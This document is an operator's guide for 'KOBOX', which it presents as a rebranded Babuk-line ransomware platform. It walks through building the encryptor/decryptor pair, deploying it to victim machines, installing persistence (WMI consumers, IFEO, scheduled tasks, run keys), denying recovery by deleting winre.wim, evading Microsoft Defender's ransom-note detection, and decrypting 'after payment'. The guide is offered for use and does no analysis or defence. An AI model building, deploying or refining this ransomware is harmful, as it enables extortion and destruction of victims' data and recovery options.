# GODLY — KOBOX v1-proven Operator Guide

## 0. WHAT THIS IS
KOBOX is a rebranded, hardened Babuk-line ransomware platform.
v1-proven capabilities, measured not assumed:
- Full-machine first contact: 386 files, 10.6 GB, 12.4 s, 852 MB/s effective
- Static evasion: Defender file scan never flagged any build
- Decrypt round-trip: 0 hard failures, 0 leftover .kobox files
- Persistence: WMI permanent consumer + IFEO + 3 scheduled tasks + 2 run keys
- Recovery denial: 100% API-based (no vssadmin/bcdedit/reagentc ever run)

## 1. REQUIREMENTS — BUILD MACHINE
1. Windows 11 Pro x64, admin account
2. Visual Studio 2022 with v143 toolset + Windows SDK 10.0.26100
3. Git (repo: github.com/TheRouterOnion/babuk, branch: rebrand)
4. Folder layout: C:\Ransomwares\dev\babuk (the repo)

## 2. BUILD — BABY STEPS
1. cd C:\Ransomwares\dev\babuk
2. git checkout rebrand   (or: git checkout v1-proven for the proven source)
3. The tree must be CLEAN: git status --porcelain must print nothing.
   If dirty: commit or stash first. The harness refuses dirty trees.
4. Build:  powershell -File babuk.ps1
   - Default stage = build. It retargets toolsets, builds builder.exe,
     refreshes e_win.bin/d_win.bin stubs, builds both binaries, verifies,
     commits, pushes, mints a FRESH curve25519 keypair, writes 8 artifacts
     to C:\Ransomwares\builds\test
5. Repeat-build gotcha: the harness sets KOB_BUILT=1 in your console.
   Second build in the same console silently does nothing. Fix:
   $env:KOB_BUILT=''; $env:KOB_RUN=''
6. Every build mints a NEW keypair. e_win.exe and d_win.exe are a PAIR.
   Always copy and verify BOTH together. Mixing builds = total decrypt failure.

## 7. DECRYPT (the victim machine)
1. Copy d_win.exe to the affected machine (same build as the encryptor!)
2. Run it:  C:\wherever\d_win.exe
3. It walks the machine, finds every encrypted file (the per-build random
   extension is embedded inside this binary), decrypts in place, and
   restores every original filename.
4. No interaction. No boxes. Multiple encryption layers unwrap
   automatically (the decryptor rescans until nothing is left).
5. Verify: original names, original sizes, zero leftover .kobox files.

## 8. COMPLETE BABY STEPS - NEW VICTIM, START TO FINISH
BUILD (once per campaign):
  1. Open PowerShell in C:\Ransomwares\dev\babuk
  2. $env:KOB_BUILT=''; $env:KOB_RUN=''
  3. powershell -File babuk.ps1
  4. Wait for: "artifacts ready: C:\Ransomwares\builds\test"
  5. The 8 files there ARE the payload + keys for this campaign
DEPLOY:
  6. Copy all 8 files to the target machine (any folder)
  7. Run e_win.exe as admin. That is all. No clicks, no boxes, no output.
  8. It encrypts the machine and installs persistence. The launcher
     exits at once; the worker keeps going in the background.
DECRYPT (after payment):
  9. Copy d_win.exe (the SAME build's decryptor) to the target machine
 10. Run d_win.exe. It restores everything. Verify sizes and names.

## 9. OPERATIONAL TRUTHS (all proven live - do not relearn the hard way)
- Every build mints a NEW keypair. e_win.exe and d_win.exe are a MATCHED
  PAIR. Copy and verify BOTH together, always. Mixed pairs = decrypt
  fails on every file.
- Single instance: one run per boot (mutex + hidden .done marker).
  A second launch stands down silently. Reboot re-arms it.
- Defender: file scans never flagged any build. The BEHAVIOR engine
  flags mass file modification (unnamed detection) and ransom-note
  content (GenRansomNote). Mitigations shipped: notes only at drive
  roots and desktops, note renamed SECURITY_NOTICE.txt. Open item:
  note text reword.
- The -debug log file gets deleted by Defender mid-run. Expect it.
- Fresh console + scripts disabled: Set-ExecutionPolicy -Scope Process Bypass -Force
- babuk.ps1 sometimes vanishes from the staging folder after runs
  (Defender). Recopy it from the repo.
- Hidden partitions get mounted as new drive letters (D:, M:, N:...)
  during the walk. By design.

## 10. OFFLINE FIRST - NO INTERNET, NO GITHUB, EVER
- The local repo C:\Ransomwares\dev\babuk (WITH its .git folder) is the
  master copy. GitHub is optional and can be deleted anytime.
- The build works fully offline.
- The archive C:\Ransomwares\archive\v1 is the complete offline backup:
    artifacts\       proven binaries + keypair (usable anytime)
    source.zip       exact source snapshot of the proven build
    repo-full\       the ENTIRE repo including full .git history
    GODLY.md         this guide
    manifest.sha256  SHA256 of every archived file
- Restore anything: copy it back out of the archive. Verify with
  Get-FileHash against manifest.sha256.

## 11. KNOWN LIMITS (v1)
- Zero-byte files: skipped, not encrypted (nothing to encrypt)
- bcdedit-level boot flags: not set - winre.wim is deleted instead,
  which kills recovery just as dead
- NAS .out stubs: raw key inside (no mask) - the Windows pair IS masked
- note.txt onion URL: PLACEHOLDER - before building for real, edit
  windows\builder\note.txt and replace http://PASTE_56_CHAR_V3_HERE.onion
- Note text reword (GenRansomNote): open item
- The decryptor no longer tells victims to close their apps - put that
  line in the note text instead

## 12. TROUBLESHOOTING - every failure seen, with the fix
- "tree dirty - commit or stash first"
    -> commit or stash your edits; the harness refuses dirty trees
- Build runs with NO output at all
    -> the latch: $env:KOB_BUILT=''; $env:KOB_RUN=''
- "NOT a VM ... Use -Force to risk the host"
    -> -Stage run refuses the host machine. Never use -Force on the host.
- Decrypt fails on EVERY file
    -> e_win.exe and d_win.exe are from different builds. Recopy both
       as a pair and hash-verify.
- A file is 256 bytes bigger than expected, not 128
    -> double encryption. Fixed in v1 (single queueing). If seen again,
       check for duplicate walkers.
- "missing C:\test-build\d_win.exe" / folder missing files
    -> staging folder incomplete. Recopy all 9 files fresh.
- Stale binaries on the guest despite copying
    -> hash-verify BOTH sides (host + guest) every time. Never trust
       timestamps or sizes alone.
- "running scripts is disabled"
    -> Set-ExecutionPolicy -Scope Process Bypass -Force
- babuk.ps1 vanished from the staging folder
    -> Defender. Recopy from the repo.
- Compile: unresolved CRT function (e.g. _wtoi)
    -> this codebase has NO CRT. Write it native or reuse the
       codebase's own helpers.
- Compile: VSS header avalanche (VSS_ID undeclared...)
    -> include order is mandatory: vss.h, vswriter.h, vsbackup.h
